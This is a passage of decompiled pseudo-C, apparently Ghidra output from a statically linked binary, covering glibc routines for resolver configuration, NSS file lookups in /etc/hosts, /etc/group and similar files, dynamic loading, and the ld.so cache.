  int *piVar5;
  int in_GS_OFFSET;
  undefined4 uVar6;
  undefined1 local_80 [48];
  undefined4 local_50;
  undefined4 local_4c;
  undefined4 local_48;
  undefined4 local_44;
  undefined4 local_40;
  undefined4 local_3c;
  undefined4 local_38;
  undefined4 local_34;
  undefined4 local_30;
  undefined4 local_2c;
  undefined4 local_28;
  undefined4 local_24;
  int local_20;
  undefined4 uStack_14;
  
  uStack_14 = 0x80dae6d;
  local_20 = *(int *)(in_GS_OFFSET + 0x14);
  cVar2 = FUN_080f3970(local_80,"/etc/resolv.conf");
  if (cVar2 != '\0') {
    iVar3 = FUN_080daa40();
    if (iVar3 != 0) {
      if (*(int *)(iVar3 + 0x10) == 0) {
LAB_080daee0:
        piVar5 = (int *)FUN_080d9bc0(0,&local_50);
        if (piVar5 == (int *)0x0) goto LAB_080daed7;
        piVar1 = *(int **)(iVar3 + 0x10);
        if (piVar1 != (int *)0x0) {
          if (*piVar1 == 0) {
            FUN_080daaf0();
          }
          iVar4 = *piVar1 + -1;
          if (iVar4 == 0) {
            FUN_08082ae0(piVar1);
          }
          else {
            *piVar1 = iVar4;
          }
        }
        *(int **)(iVar3 + 0x10) = piVar5;
        cVar2 = FUN_080f3830(local_80,&local_50);
        if (cVar2 == '\0') {
          *(undefined4 *)(iVar3 + 0x14) = 0xffffffff;
          *(undefined4 *)(iVar3 + 0x18) = 0xffffffff;
        }
        else {
          *(undefined4 *)(iVar3 + 0x14) = local_50;
          *(undefined4 *)(iVar3 + 0x18) = local_4c;
          *(undefined4 *)(iVar3 + 0x1c) = local_48;
          *(undefined4 *)(iVar3 + 0x20) = local_44;
          *(undefined4 *)(iVar3 + 0x24) = local_40;
          *(undefined4 *)(iVar3 + 0x28) = local_3c;
          *(undefined4 *)(iVar3 + 0x2c) = local_38;
          *(undefined4 *)(iVar3 + 0x30) = local_34;
          *(undefined4 *)(iVar3 + 0x34) = local_30;
          *(undefined4 *)(iVar3 + 0x38) = local_2c;
          *(undefined4 *)(iVar3 + 0x3c) = local_28;
          *(undefined4 *)(iVar3 + 0x40) = local_24;
        }
LAB_080daf8a:
        if (*piVar5 == 0) {
          uVar6 = 0xa7;
LAB_080db03f:
          FUN_080691e0("conf->__refcount > 0","resolv_conf.c",uVar6,"__resolv_conf_get_current");
        }
        iVar3 = *piVar5 + 1;
        *piVar5 = iVar3;
        if (iVar3 == 0) {
          uVar6 = 0xa9;
          goto LAB_080db03f;
        }
      }
      else {
        cVar2 = FUN_080f3830(local_80,iVar3 + 0x14);
        if (cVar2 == '\0') goto LAB_080daee0;
        piVar5 = *(int **)(iVar3 + 0x10);
        if (piVar5 != (int *)0x0) goto LAB_080daf8a;
LAB_080daed7:
        piVar5 = (int *)0x0;
      }
      iVar3 = DAT_081a1b1c;
      LOCK();
      DAT_081a1b1c = 0;
      UNLOCK();
      if (1 < iVar3) {
        FUN_0807a240(&DAT_081a1b1c);
      }
      goto LAB_080dafac;
    }
  }
  piVar5 = (int *)0x0;
LAB_080dafac:
  if (local_20 == *(int *)(in_GS_OFFSET + 0x14)) {
    return piVar5;
  }
  FUN_08096780();
}

// ---- FUN_080dc250 @ 080dc250 ----
undefined4 FUN_080dc250(int *param_1,undefined4 param_2,undefined4 param_3,undefined4 param_4)

{
  char cVar1;
  undefined4 uVar2;
  int in_GS_OFFSET;
  int local_24;
  int local_20;
  undefined4 uStack_14;
  
  uStack_14 = 0x80dc25d;
  local_20 = *(int *)(in_GS_OFFSET + 0x14);
  cVar1 = FUN_080dd0d0(5,&local_24);
  if (cVar1 == '\0') {
    uVar2 = 0xffffffff;
  }
  else {
    *param_1 = local_24;
    if (local_24 == 0) {
      FUN_080691e0("*ni != NULL","XXX-lookup.c",0x38,"__nss_hosts_lookup2");
    }
    uVar2 = FUN_080dd4e0(param_1,param_2,param_3,param_4);
  }
  if (local_20 == *(int *)(in_GS_OFFSET + 0x14)) {
    return uVar2;
  }
  FUN_08096780();
}

// ---- FUN_080dd370 @ 080dd370 ----
void FUN_080dd370(char *param_1)

{
  undefined4 *puVar1;
  int iVar2;
  undefined4 *puVar3;
  
  puVar1 = DAT_081a1b24;
  if (*param_1 == '\0') {
    if (DAT_081a1b24 != (undefined4 *)0x0) {
      DAT_081a1b24 = (undefined4 *)0x0;
      return;
    }
  }
  else {
    if (DAT_081a1b24 == (undefined4 *)0x0) {
      FUN_080691e0("local != NULL","nss_database.c",0x20b,"__nss_database_fork_subprocess");
    }
    puVar3 = DAT_081a1b24;
    for (iVar2 = 0x1e; param_1 = param_1 + 4, iVar2 != 0; iVar2 = iVar2 + -1) {
      *puVar3 = *(undefined4 *)param_1;
      puVar3 = puVar3 + 1;
    }
    puVar1[0x1e] = 0;
  }
  return;
}

// ---- FUN_080df000 @ 080df000 ----
void __regparm3 FUN_080df000(int param_1,undefined4 param_2)

{
  int iVar1;
  int iVar2;
  uint uVar3;
  uint uVar4;
  int iVar5;
  
  iVar1 = FUN_080deda0(param_2);
  if (iVar1 == 0) {
    FUN_08084400(param_2);
    return;
  }
  iVar2 = FUN_0808e9b0(param_2);
  iVar5 = *(int *)(param_1 + 0x1c8);
  if (iVar5 == 0) {
    if (**(char **)(param_1 + 4) != '\0') {
      FUN_080691e0("(l)->l_name[0] == \'\\0\' || is_rtld_link_map (l)","dl-load.c",0x188,
                   "expand_dynamic_string_token");
    }
    iVar5 = FUN_080e4620();
    *(int *)(param_1 + 0x1c8) = iVar5;
    if (iVar5 - 1U < 0xfffffffe) goto LAB_080df06b;
  }
  else if (iVar5 != -1) {
LAB_080df06b:
    uVar3 = FUN_0808e9b0(iVar5);
    goto LAB_080df081;
  }
  uVar3 = 0;
LAB_080df081:
  uVar4 = 0x12;
  if (0x11 < DAT_081a19d4) {
    uVar4 = DAT_081a19d4;
  }
  if (uVar4 < uVar3) {
    uVar4 = uVar3;
  }
  iVar1 = FUN_08082610((uVar4 - 4) * iVar1 + 1 + iVar2);
  if (iVar1 != 0) {
    FUN_080dee60(param_1,param_2,iVar1);
  }
  return;
}

// ---- FUN_080e6a80 @ 080e6a80 ----
undefined4 FUN_080e6a80(undefined4 param_1)

{
  int *piVar1;
  int iVar2;
  undefined1 *puVar3;
  int iVar4;
  int iVar5;
  uint uVar6;
  undefined4 uVar7;
  int *piVar8;
  undefined1 *puVar9;
  undefined1 auStack_2c [8];
  int *local_24;
  int *local_20;
  undefined4 uStack_14;
  undefined1 *puVar10;
  
  uStack_14 = 0x80e6a8f;
  if ((DAT_081a19d0 & 1) != 0) {
    FUN_0809f7e0(" search cache=%s\n","/etc/ld.so.cache");
  }
  puVar10 = auStack_2c;
  puVar9 = auStack_2c;
  if (DAT_081a1b48 == (int *)0x0) {
    piVar8 = (int *)FUN_080e3ea0("/etc/ld.so.cache",&DAT_081a1b40,1);
    uVar6 = DAT_081a1b40;
    if (piVar8 != (int *)0xffffffff) {
      if (0x30 < DAT_081a1b40) {
        local_20 = piVar8;
        iVar4 = thunk_FUN_080840e0(piVar8,"glibc-ld.so.cache1.1",0x14);
        piVar8 = local_20;
        if ((iVar4 != 0) || (uVar6 / 0x18 - 2 < (uint)local_20[5])) goto LAB_080e6bc4;
        if ((*(byte *)(local_20 + 7) != 0) && ((*(byte *)(local_20 + 7) & 3) != 2)) {
          FUN_08094bc0(local_20,uVar6);
          DAT_081a1b44 = (int *)0xffffffff;
          DAT_081a1b48 = (int *)0xffffffff;
          return 0;
        }
        DAT_081a1b44 = local_20;
        DAT_081a1b48 = local_20;
        goto LAB_080e6ac4;
      }
      if (0x10 < DAT_081a1b40) {
LAB_080e6bc4:
        if ((((*piVar8 == 0x732e646c) && (piVar8[1] == 0x2e312d6f)) &&
            (*(int *)((int)piVar8 + 7) == 0x302e372e)) &&
           (piVar1 = (int *)piVar8[3], local_20 = piVar1, piVar1 <= (int *)((uVar6 - 0x10) / 0xc)))
        {
          local_20 = piVar8 + (int)piVar1 * 3 + 4;
          DAT_081a1b48 = piVar8;
          if ((uVar6 < (int)piVar1 * 0xc + 0x40U) ||
             (local_24 = piVar8, DAT_081a1b44 = local_20,
             iVar4 = thunk_FUN_080840e0(local_20,"glibc-ld.so.cache1.1",0x14), piVar8 = local_24,
             piVar1 = local_20, iVar4 != 0)) {
            local_20 = piVar1;
            DAT_081a1b44 = (int *)0xffffffff;
          }
          else if ((*(byte *)(local_20 + 7) != 0) && ((*(byte *)(local_20 + 7) & 3) != 2)) {
            DAT_081a1b48 = (int *)0xffffffff;
            DAT_081a1b44 = (int *)0xffffffff;
            FUN_08094bc0(local_24,uVar6);
            if (DAT_081a1b48 == (int *)0x0) {
              FUN_080691e0("cache != NULL","dl-cache.c",0x1c9,"_dl_load_cache_lookup");
            }
            goto LAB_080e6ab5;
          }
          goto LAB_080e6ac4;
        }
      }
      FUN_08094bc0(piVar8,uVar6);
    }
    DAT_081a1b48 = (int *)0xffffffff;
  }
  else {
LAB_080e6ab5:
    piVar8 = DAT_081a1b48;
    if (DAT_081a1b48 == (int *)0xffffffff) {
      return 0;
    }
LAB_080e6ac4:
    if (DAT_081a1b44 == (int *)0xffffffff) {
      local_20 = (int *)piVar8[3];
      local_24 = piVar8 + 4;
      iVar4 = FUN_080e6900(local_20,0xc,param_1);
    }
    else {
      iVar4 = FUN_080e6900(DAT_081a1b44[5],0x18,param_1);
    }
    if ((DAT_081a19d0 & 1) == 0) {
      if (iVar4 != 0) {
LAB_080e6afe:
        iVar5 = FUN_0808e9b0(iVar4);
        puVar3 = auStack_2c;
        while (puVar10 != auStack_2c + -(iVar5 + 0x1cU & 0xfffff000)) {
          puVar9 = puVar3 + -0x1000;
          *(undefined4 *)(puVar3 + -4) = *(undefined4 *)(puVar3 + -4);
          puVar10 = puVar3 + -0x1000;
          puVar3 = puVar3 + -0x1000;
        }
        uVar6 = iVar5 + 0x1cU & 0xff0;
        iVar2 = -uVar6;
        if (uVar6 != 0) {
          *(undefined4 *)(puVar9 + -4) = *(undefined4 *)(puVar9 + -4);
        }
        *(int *)(puVar9 + iVar2 + -8) = iVar5 + 1;
        *(int *)(puVar9 + iVar2 + -0xc) = iVar4;
        *(uint *)(puVar9 + iVar2 + -0x10) = (uint)(puVar9 + iVar2 + 0xf) & 0xfffffff0;
        *(undefined4 *)(puVar9 + iVar2 + -0x14) = 0x80e6b53;
        FUN_0808e400();
        *(uint *)(puVar9 + iVar2 + -0x10) = (uint)(puVar9 + iVar2 + 0xf) & 0xfffffff0;
        *(undefined4 *)(puVar9 + iVar2 + -0x14) = 0x80e6b5b;
        uVar7 = FUN_08084400();
        return uVar7;
      }
    }
    else if (iVar4 != 0) {
      FUN_0809f7e0("  trying file=%s\n",iVar4);
      goto LAB_080e6afe;
    }
  }
  return 0;
}

// ---- FUN_080e9c20 @ 080e9c20 ----
int FUN_080e9c20(undefined4 *param_1,undefined4 *param_2)

{
  undefined4 *puVar1;
  int iVar2;
  undefined4 *puVar3;
  
  if (param_2[4] == 0) {
    puVar3 = (undefined4 *)param_2[7];
  }
  else {
    puVar3 = param_2 + 7;
  }
  if (param_1[4] == 0) {
    puVar1 = (undefined4 *)param_1[7];
  }
  else {
    puVar1 = param_1 + 7;
  }
  iVar2 = thunk_FUN_08084380(puVar1,puVar3);
  if (iVar2 == 0) {
    iVar2 = thunk_FUN_08084380(*param_1,*param_2);
    if (iVar2 == 0) {
      iVar2 = thunk_FUN_08084380(param_1[2],param_2[2]);
      if (iVar2 == 0) {
        iVar2 = param_1[1] - param_2[1];
      }
    }
  }
  return iVar2;
}

// ---- FUN_080f8b60 @ 080f8b60 ----
char * FUN_080f8b60(char *param_1,uint param_2,char *param_3,char *param_4,undefined4 param_5,
                   undefined4 param_6,undefined4 param_7)

{
  int iVar1;
  char **ppcVar2;
  char *pcStack_ac;
  char *pcStack_a8;
  undefined1 *puStack_a4;
  char *pcStack_a0;
  char *local_9c;
  uint local_98;
  undefined *local_94;
  char *local_90;
  char *local_8c;
  undefined4 local_88;
  char local_84;
  undefined4 local_80;
  undefined4 local_7c;
  undefined4 local_78;
  char local_74 [4];
  int local_70;
  undefined *local_64;
  undefined4 uStack_14;
  
  uStack_14 = 0x80f8b6d;
  if ((param_2 & 3) == 0) {
    pcStack_a0 = "invalid mode for dlopen()";
LAB_080f8dde:
    puStack_a4 = (undefined1 *)0x0;
    pcStack_a8 = param_1;
    pcStack_ac = (char *)0x16;
    FUN_080dd820();
  }
  pcStack_ac = (char *)&DAT_08191ba8;
  FUN_0807c9c0();
  ppcVar2 = &local_9c;
  if (param_4 == (char *)0xffffffff) goto LAB_080f8db8;
  if (((uint)(param_4 + 2) & 0xfffffffd) != 0) {
    pcStack_a0 = "invalid target namespace in dlmopen()";
    goto LAB_080f8dde;
  }
  local_9c = param_1;
  local_8c = param_4;
  local_98 = param_2;
  local_80 = param_5;
  local_7c = param_6;
  local_78 = param_7;
  if (param_4 == (char *)0xfffffffe) {
LAB_080f8c0a:
    pcStack_a8 = local_74;
    pcStack_ac = param_3;
    iVar1 = FUN_080f7a00();
    if (iVar1 != 0) {
      local_64 = PTR_DAT_08191c00;
    }
    pcStack_ac = local_8c;
    local_94 = local_64;
    if (local_8c == (char *)0xfffffffe) {
      pcStack_ac = *(char **)(local_64 + 0x18);
      local_8c = pcStack_ac;
    }
  }
  else {
    pcStack_a8 = (char *)0x24;
    pcStack_ac = param_1;
    iVar1 = thunk_FUN_080841d0();
    if (iVar1 != 0) goto LAB_080f8c0a;
    pcStack_a8 = (char *)0x2f;
    pcStack_ac = param_1;
    iVar1 = thunk_FUN_080841d0();
    if (iVar1 == 0) goto LAB_080f8c0a;
    local_94 = (undefined *)0x0;
    pcStack_ac = (char *)0x0;
  }
  pcStack_a8 = param_1;
  local_90 = (char *)FUN_080e1820();
  if ((((local_90 == (char *)0x0) || (*(int *)(local_90 + 0x16c) == 0)) ||
      (((param_2 & 0x100) != 0 && ((local_90[0x1a4] & 0x20U) == 0)))) ||
     (((param_2 & 0x1000) != 0 && (local_90[0x1a7] == '\0')))) {
    pcStack_a8 = &LAB_080f8830;
    pcStack_ac = local_74;
    puStack_a4 = (undefined1 *)&local_9c;
    param_1 = (char *)FUN_080dd890();
    FUN_080e6e10();
    if (-1 < (int)local_8c) {
      *(undefined4 *)(&DAT_08191c10 + (int)local_8c * 0x40) = local_88;
    }
    if (local_70 != 0) {
      if (local_84 == '\0') {
        *(undefined4 *)(&DAT_08191c14 + (int)local_8c * 0x40) = 0;
      }
      if (local_90 != (char *)0x0) {
        pcStack_a8 = (char *)0x1;
        pcStack_ac = local_90;
        FUN_080f6700();
      }
      pcStack_ac = (char *)&DAT_08191ba8;
      FUN_0807d220();
      puStack_a4 = (undefined1 *)0x0;
      ppcVar2 = &pcStack_ac;
      pcStack_ac = param_1;
      pcStack_a8 = local_74;
      FUN_080dd7c0();
LAB_080f8db8:
      *(undefined4 **)((int)ppcVar2 + -0x10) = &DAT_08191ba8;
      *(undefined4 *)((int)ppcVar2 + -0x14) = 0x80f8dc1;
      FUN_0807d220();
      *(char **)((int)ppcVar2 + -0x14) = "no more namespaces available for dlmopen()";
      *(undefined4 *)((int)ppcVar2 + -0x18) = 0;
      *(char **)((int)ppcVar2 + -0x1c) = param_1;
      *(undefined4 *)((int)ppcVar2 + -0x20) = 0x16;
      *(undefined **)((int)ppcVar2 + -0x24) = &UNK_080f8dd2;
      FUN_080dd820();
    }
    pcStack_ac = local_8c;
    iVar1 = FUN_0809f1b0();
    if (*(int *)(iVar1 + 0xc) != 0) {
      pcStack_a0 = "_dl_open";
      pcStack_a8 = "dl-open.c";
      puStack_a4 = (undefined1 *)0x3b4;
      pcStack_ac = "r_state == RT_CONSISTENT";
      FUN_080691e0();
    }
  }
  else {
    *(int *)(local_90 + 0x1a0) = *(int *)(local_90 + 0x1a0) + 1;
  }
  pcStack_ac = (char *)&DAT_08191ba8;
  FUN_0807d220();
  return local_90;
}

// ---- FUN_080fbc20 @ 080fbc20 ----

undefined4
FUN_080fbc20(uint *param_1,undefined4 param_2,int *param_3,uint *param_4,uint param_5,uint param_6)

{
  byte bVar1;
  char cVar2;
  int iVar3;
  uint uVar4;
  uint uVar5;
  
  uVar5 = param_6 & 0xfffff;
  *param_4 = param_6 >> 0x1f;
  *param_3 = (param_6 >> 0x14 & 0x7ff) - 0x3ff;
  param_1[1] = uVar5;
  *param_1 = param_5;
  if ((param_6 >> 0x10 & 0x7ff0) != 0) {
    param_1[1] = uVar5 | 0x100000;
    return 2;
  }
  if (param_5 == 0) {
    if (uVar5 == 0) {
      *param_3 = 0;
      return 2;
    }
  }
  else if (uVar5 == 0) {
    uVar5 = 0x1f;
    if (param_5 != 0) {
      for (; param_5 >> uVar5 == 0; uVar5 = uVar5 - 1) {
      }
    }
    uVar5 = uVar5 ^ 0x1f;
    cVar2 = (char)uVar5;
    if ((int)uVar5 < 0xb) {
      uVar4 = param_5 >> (0xbU - cVar2 & 0x1f);
      param_5 = param_5 << (cVar2 + 0x15U & 0x1f);
    }
    else {
      uVar4 = param_5 << (cVar2 - 0xbU & 0x1f);
      param_5 = 0;
    }
    param_1[1] = uVar4;
    *param_1 = param_5;
    *param_3 = -0x413 - uVar5;
    return 2;
  }
  uVar4 = 0x1f;
  if (uVar5 != 0) {
    for (; uVar5 >> uVar4 == 0; uVar4 = uVar4 - 1) {
    }
  }
  iVar3 = (uVar4 ^ 0x1f) - 0xb;
  bVar1 = (byte)iVar3;
  *param_1 = param_5 << (bVar1 & 0x1f);
  param_1[1] = uVar5 << (bVar1 & 0x1f) | param_5 >> (-bVar1 & 0x1f);
  *param_3 = -0x3fe - iVar3;
  return 2;
}

// ---- FUN_08107b20 @ 08107b20 ----
void FUN_08107b20(void)

{
  FUN_08116ec0(0,"/etc/aliases");
  return;
}

// ---- FUN_08107b70 @ 08107b70 ----
int FUN_08107b70(int param_1,undefined4 param_2,undefined4 param_3,undefined4 param_4)

{
  int iVar1;
  int in_GS_OFFSET;
  undefined4 local_24;
  int local_20;
  undefined4 uStack_14;
  
  uStack_14 = 0x8107b7d;
  local_20 = *(int *)(in_GS_OFFSET + 0x14);
  iVar1 = FUN_08116ce0(&local_24,0,"/etc/aliases",param_4,0);
  if (iVar1 == 1) {
    *(undefined4 *)(param_1 + 0xc) = 1;
    do {
      iVar1 = FUN_08107520(param_2,param_3,param_4);
    } while (iVar1 == 2);
    FUN_08116e70(local_24);
  }
  if (local_20 == *(int *)(in_GS_OFFSET + 0x14)) {
    return iVar1;
  }
  FUN_08096780();
}

// ---- FUN_08107c20 @ 08107c20 ----
int FUN_08107c20(int param_1,int param_2,undefined4 param_3,undefined4 param_4,undefined4 param_5)

{
  int iVar1;
  int iVar2;
  int *in_GS_OFFSET;
  
  if (param_1 == 0) {
    *(undefined4 *)(*in_GS_OFFSET + -0x10) = 0x16;
    return -1;
  }
  iVar1 = FUN_081170a0("/etc/aliases");
  if (iVar1 == 0) {
    iVar2 = -2;
    if (*(int *)(*in_GS_OFFSET + -0x10) != 0xb) {
      return -1;
    }
  }
  else {
    *(undefined4 *)(param_2 + 0xc) = 1;
    do {
      iVar2 = FUN_08107520(param_3,param_4,param_5);
    } while (iVar2 == 2);
    FUN_08072c70(iVar1);
  }
  return iVar2;
}

// ---- FUN_08107fe0 @ 08107fe0 ----
int FUN_08107fe0(undefined4 param_1,undefined4 param_2,undefined4 param_3,undefined4 param_4)

{
  int iVar1;
  int in_GS_OFFSET;
  undefined4 local_24;
  int local_20;
  undefined4 uStack_14;
  
  uStack_14 = 0x8107fed;
  local_20 = *(int *)(in_GS_OFFSET + 0x14);
  iVar1 = FUN_08116ce0(&local_24,1,"/etc/ethers",param_4,0);
  if (iVar1 == 1) {
    iVar1 = FUN_08107e80(param_3,param_4);
    FUN_08116e70(local_24);
  }
  if (local_20 == *(int *)(in_GS_OFFSET + 0x14)) {
    return iVar1;
  }
  FUN_08096780();
}

// ---- FUN_08108350 @ 08108350 ----
int FUN_08108350(undefined4 param_1,undefined4 param_2,undefined4 param_3,undefined4 param_4)

{
  int iVar1;
  int in_GS_OFFSET;
  undefined4 local_24;
  int local_20;
  undefined4 uStack_14;
  
  uStack_14 = 0x810835d;
  local_20 = *(int *)(in_GS_OFFSET + 0x14);
  iVar1 = FUN_08116ce0(&local_24,2,"/etc/group",param_4,0);
  if (iVar1 == 1) {
    iVar1 = FUN_081081f0(param_3,param_4);
    FUN_08116e70(local_24);
  }
  if (local_20 == *(int *)(in_GS_OFFSET + 0x14)) {
    return iVar1;
  }
  FUN_08096780();
}

// ---- FUN_081084c0 @ 081084c0 ----
int FUN_081084c0(int param_1,undefined4 *param_2,undefined4 param_3,undefined4 param_4,
                undefined4 param_5)

{
  int iVar1;
  int iVar2;
  int *in_GS_OFFSET;
  
  iVar1 = FUN_081170a0("/etc/group");
  if (iVar1 == 0) {
    iVar1 = -2;
    if (*(int *)(*in_GS_OFFSET + -0x10) != 0xb) {
      iVar1 = -1;
    }
    return iVar1;
  }
  do {
    iVar2 = FUN_081081f0(param_4,param_5);
    if (iVar2 != 1) break;
  } while ((param_2[2] != param_1) || ((*(char *)*param_2 - 0x2bU & 0xfd) == 0));
  FUN_08072c70(iVar1);
  return iVar2;
}

// ---- FUN_081093f0 @ 081093f0 ----
void FUN_081093f0(void)

{
  FUN_08116ec0(3,"/etc/hosts");
  return;
}

// ---- FUN_08109440 @ 08109440 ----
int FUN_08109440(undefined4 param_1,undefined4 param_2,undefined4 param_3,undefined4 param_4,
                undefined4 param_5)

{
  int iVar1;
  int in_GS_OFFSET;
  undefined4 local_24;
  int local_20;
  undefined4 uStack_14;
  
  uStack_14 = 0x810944d;
  local_20 = *(int *)(in_GS_OFFSET + 0x14);
  iVar1 = FUN_08116ce0(&local_24,3,"/etc/hosts",param_4,param_5);
  if (iVar1 == 1) {
    iVar1 = FUN_081085a0(param_3,param_4,param_5,2,0);
    FUN_08116e70(local_24);
  }
  if (local_20 == *(int *)(in_GS_OFFSET + 0x14)) {
    return iVar1;
  }
  FUN_08096780();
}

// ---- FUN_081095e0 @ 081095e0 ----
int FUN_081095e0(undefined4 param_1,undefined4 param_2,undefined4 *param_3,int param_4,uint param_5,
                undefined4 param_6,undefined4 param_7,undefined4 param_8,undefined4 *param_9)

{
  int *piVar1;
  int iVar2;
  int iVar3;
  int iVar4;
  uint uVar5;
  int *piVar6;
  int *in_GS_OFFSET;
  bool bVar7;
  int local_28;
  
  uVar5 = -param_4 & 3;
  iVar2 = 0;
  if (uVar5 < param_5) {
    iVar2 = param_5 - uVar5;
  }
  iVar3 = FUN_081170a0("/etc/hosts");
  if (iVar3 == 0) {
    local_28 = -2;
    if (*(int *)(*in_GS_OFFSET + -0x10) != 0xb) {
      local_28 = -1;
    }
  }
  else {
    while( true ) {
      iVar4 = FUN_081085a0(iVar2,param_6,param_7,param_2,0);
      if (iVar4 != 1) {
        FUN_08072c70(iVar3);
        return iVar4;
      }
      iVar4 = thunk_FUN_08084180(param_1,*param_3);
      if (iVar4 == 0) break;
      piVar6 = (int *)param_3[1];
      iVar4 = *piVar6;
      while (iVar4 != 0) {
        iVar4 = thunk_FUN_08084180(param_1,iVar4);
        if (iVar4 == 0) goto LAB_081096b3;
        piVar1 = piVar6 + 1;
        piVar6 = piVar6 + 1;
        iVar4 = *piVar1;
      }
    }
LAB_081096b3:
    bVar7 = true;
    local_28 = 1;
    if (((byte)DAT_081a1b0c & 0x10) != 0) {
      local_28 = FUN_08108af0(param_3,uVar5 + param_4,iVar2,param_6,param_7);
      bVar7 = local_28 == 1;
    }
    FUN_08072c70(iVar3);
    if ((param_9 != (undefined4 *)0x0) && (bVar7)) {
      *param_9 = *param_3;
      return local_28;
    }
  }
  return local_28;
}

// ---- FUN_081097e0 @ 081097e0 ----
int FUN_081097e0(undefined4 param_1,int *param_2,undefined4 *param_3,uint param_4,int *param_5,
                undefined4 *param_6)

{
  undefined4 *puVar1;
  int iVar2;
  bool bVar3;
  int iVar4;
  uint uVar5;
  int iVar6;
  int iVar7;
  undefined4 *puVar8;
  undefined4 uVar9;
  int *in_GS_OFFSET;
  bool bVar10;
  int *local_60;
  undefined4 local_34;
  int *local_30;
  undefined4 local_2c;
  undefined4 local_28;
  undefined4 *local_24;
  
  local_60 = param_2;
  iVar2 = in_GS_OFFSET[5];
  iVar4 = FUN_081170a0("/etc/hosts");
  bVar3 = false;
  if (iVar4 != 0) {
    do {
      while( true ) {
        local_30 = (int *)0x0;
        uVar5 = -(int)param_3 & 3;
        bVar10 = param_4 < uVar5;
        param_4 = param_4 - uVar5;
        param_3 = (undefined4 *)((int)param_3 + uVar5);
        if (bVar10) {
          param_4 = 0;
        }
        iVar6 = FUN_081085a0(param_4,param_5,param_6,0,0);
        if (iVar6 != 1) {
          if ((iVar6 != 0) || (!bVar3)) goto LAB_08109a95;
          if (((byte)DAT_081a1b0c & 0x10) == 0) {
            FUN_080691e0("(_res_hconf.flags & HCONF_FLAG_MULTI) != 0","nss_files/files-hosts.c",
                         0x1e2,"_nss_files_gethostbyname4_r");
          }
          goto LAB_08109a90;
        }
        iVar6 = thunk_FUN_08084180(param_1,local_34);
        if (iVar6 == 0) break;
        if (_SUB_00000000 != 0) {
          iVar6 = 0;
          iVar7 = _SUB_00000000;
          do {
            iVar7 = thunk_FUN_08084180(param_1,iVar7);
            if (iVar7 == 0) {
              iVar6 = iVar6 + 1;
              local_30 = (int *)(iVar6 * 4);
              goto LAB_08109917;
            }
            iVar6 = iVar6 + 1;
            iVar7 = *(int *)(iVar6 * 4);
          } while (iVar7 != 0);
        }
      }
      iVar6 = 0;
LAB_08109917:
      iVar7 = *local_30;
      while (iVar7 != 0) {
        iVar6 = iVar6 + 1;
        iVar7 = *(int *)(iVar6 * 4);
      }
      puVar1 = (undefined4 *)(iVar6 * 4 + 4);
      if (param_4 < (uint)((int)puVar1 - (int)param_3)) {
        FUN_080691e0("buflen >= bufferend - buffer","nss_files/files-hosts.c",0x1b1,
                     "_nss_files_gethostbyname4_r");
      }
      if (local_24[1] != 0) {
        FUN_080691e0("result.h_addr_list[1] == NULL","nss_files/files-hosts.c",0x1ba,
                     "_nss_files_gethostbyname4_r");
      }
      param_4 = param_4 - ((int)puVar1 - (int)param_3);
      puVar8 = (undefined4 *)*local_60;
      param_3 = puVar1;
      if ((undefined4 *)*local_60 == (undefined4 *)0x0) {
        if ((param_4 == 0) || (param_4 < 0x20)) {
          iVar6 = -2;
          *param_5 = 0x22;
          *param_6 = 0xffffffff;
          FUN_08072c70(iVar4);
          goto LAB_08109a41;
        }
        param_4 = param_4 - 0x20;
        *local_60 = (int)puVar1;
        param_3 = (undefined4 *)(iVar6 * 4 + 0x24);
        puVar8 = puVar1;
      }
      *puVar8 = 0;
      uVar9 = 0;
      if (!bVar3) {
        uVar9 = local_34;
      }
      iVar6 = *local_60;
      *(undefined4 *)(iVar6 + 4) = uVar9;
      uVar9 = *local_24;
      *(undefined4 *)(iVar6 + 8) = local_2c;
      FUN_0808e400(iVar6 + 0xc,uVar9,local_28);
      local_60 = (int *)*local_60;
      local_60[7] = 0;
      if (((byte)DAT_081a1b0c & 0x10) == 0) goto LAB_08109a90;
      bVar3 = true;
    } while( true );
  }
  if (*(int *)(*in_GS_OFFSET + -0x10) == 0xb) {
    iVar6 = -2;
    *param_5 = 0xb;
    *param_6 = 2;
  }
  else {
    iVar6 = -1;
    *param_5 = *(int *)(*in_GS_OFFSET + -0x10);
    *param_6 = 1;
  }
LAB_08109a41:
  if (iVar2 == in_GS_OFFSET[5]) {
    return iVar6;
  }
  FUN_08096780();
LAB_08109a90:
  iVar6 = 1;
LAB_08109a95:
  FUN_08072c70(iVar4);
  goto LAB_08109a41;
}

// ---- FUN_08109bd0 @ 08109bd0 ----
undefined4 FUN_08109bd0(char *param_1,int param_2)

{
  bool bVar1;
  int *piVar2;
  uint *puVar3;
  int iVar4;
  int iVar5;
  int iVar6;
  undefined4 uVar7;
  int iVar8;
  int iVar9;
  int *in_GS_OFFSET;
  int local_28 [5];
  undefined4 uStack_14;
  
  uStack_14 = 0x8109bdd;
  local_28[2] = in_GS_OFFSET[5];
  if (*param_1 != '\0') {
    puVar3 = (uint *)FUN_081170a0("/etc/netgroup");
    if (puVar3 != (uint *)0x0) {
      local_28[0] = 0;
      local_28[1] = 0;
      iVar4 = FUN_0808e9b0(param_1);
      *(undefined4 *)(param_2 + 0x18) = *(undefined4 *)(param_2 + 0x10);
      piVar2 = local_28 + 1;
LAB_08109c60:
      if ((*puVar3 & 0x10) != 0) {
LAB_08109eb0:
        FUN_08082ae0(local_28[0]);
        FUN_08072c70(puVar3);
        uVar7 = 0;
LAB_08109ecb:
        FUN_08082ae0(*(undefined4 *)(param_2 + 0x10));
        *(undefined4 *)(param_2 + 0x10) = 0;
        *(undefined4 *)(param_2 + 0x14) = 0;
        *(undefined4 *)(param_2 + 0x18) = 0;
        goto LAB_08109d7b;
      }
      iVar5 = FUN_080c4140(local_28,piVar2,puVar3);
      iVar9 = local_28[0];
      if (iVar5 < 0) goto LAB_08109eb0;
      if (((iVar5 <= iVar4) || (iVar6 = FUN_08087140(local_28[0],param_1,iVar4), iVar6 != 0)) ||
         ((*(byte *)(*(int *)(*in_GS_OFFSET + -0x2c) + 1 + *(char *)(iVar9 + iVar4) * 2) & 0x20) ==
          0)) {
        if (1 < iVar5) {
          bVar1 = false;
LAB_08109cf0:
          while (*(char *)(local_28[0] + -1 + iVar5) == '\n') {
            while( true ) {
              if (*(char *)(local_28[0] + -2 + iVar5) != '\\') goto LAB_08109d43;
              if (bVar1) break;
              iVar5 = FUN_080c4140(local_28,piVar2,puVar3);
              if ((iVar5 < 1) || (iVar5 == 1)) goto LAB_08109c60;
              if (*(char *)(local_28[0] + -1 + iVar5) != '\n') goto LAB_08109d43;
            }
